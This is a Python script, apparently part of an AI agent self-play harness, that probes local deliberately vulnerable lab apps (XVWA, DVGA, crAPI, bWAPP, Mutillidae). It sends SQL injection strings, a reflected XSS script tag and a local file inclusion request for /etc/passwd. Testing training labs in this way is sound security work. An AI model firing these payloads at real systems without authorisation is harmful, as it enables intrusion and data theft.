# -*- coding: utf-8 -*-
# Probe endpoint vuln lab BARU pakai tool harness asli (nama tool_*, arg dict).
import sys, json
sys.path.insert(0, "/home/ubuntu")
import agentic_selfplay_vllm as A

def tp(url, param, payload):
    try:
        r = A.tool_test_param({"url": url, "param": param, "payload": payload})
        d = json.loads(r) if isinstance(r, str) and r.strip().startswith("{") else {"raw": str(r)[:120]}
        trues = {k: v for k, v in d.items() if v is True and (k.endswith("_confirmed") or k.endswith("_signature") or k.endswith("_blind"))}
        return {"status": d.get("status"), "flags_true": trues}
    except Exception as e:
        return {"err": str(e)[:100]}

def body(url):
    try:
        r = A.tool_get_body_summary({"url": url})
        d = json.loads(r) if isinstance(r, str) and r.strip().startswith("{") else {"raw": str(r)[:150]}
        return {"status": d.get("status"), "len": d.get("body_len"), "title": (d.get("title") or "")[:50]}
    except Exception as e:
        return {"err": str(e)[:100]}

print("### XVWA(8086) SQLi/XSS ###")
print(" sqli item=' ->", tp("http://localhost:8086/vulnerabilities/sqli/?item=1", "item", "'"))
print(" sqli union ->", tp("http://localhost:8086/vulnerabilities/sqli/?item=1", "item", "' OR '1'='1"))
print(" xss item ->", tp("http://localhost:8086/vulnerabilities/reflected_xss/?item=x", "item", "<script>alert(1)</script>"))

print("### DVGA(8085) GraphQL ###")
print(" /graphql body ->", body("http://localhost:8085/graphql"))
print(" /graphiql body ->", body("http://localhost:8085/graphiql"))

print("### crAPI(8888) ###")
print(" signup body ->", body("http://localhost:8888/identity/api/auth/signup"))
print(" dashboard ->", body("http://localhost:8888/identity/api/v2/user/dashboard"))

print("### bWAPP(8083) tanpa-login (banyak redirect ke login) ###")
print(" sqli title=' ->", tp("http://localhost:8083/sqli_1.php?title=x&action=search", "title", "'"))
print(" xss firstname ->", tp("http://localhost:8083/xss_get.php?firstname=x&lastname=y&form=submit", "firstname", "<script>alert(1)</script>"))

print("### Mutillidae(8084) ###")
print(" lfi page ->", body("http://localhost:8084/index.php?page=/etc/passwd"))
print(" sqli user ->", tp("http://localhost:8084/index.php?page=user-info.php&username=x&password=y&user-info-php-submit-button=View+Account+Details", "username", "'"))
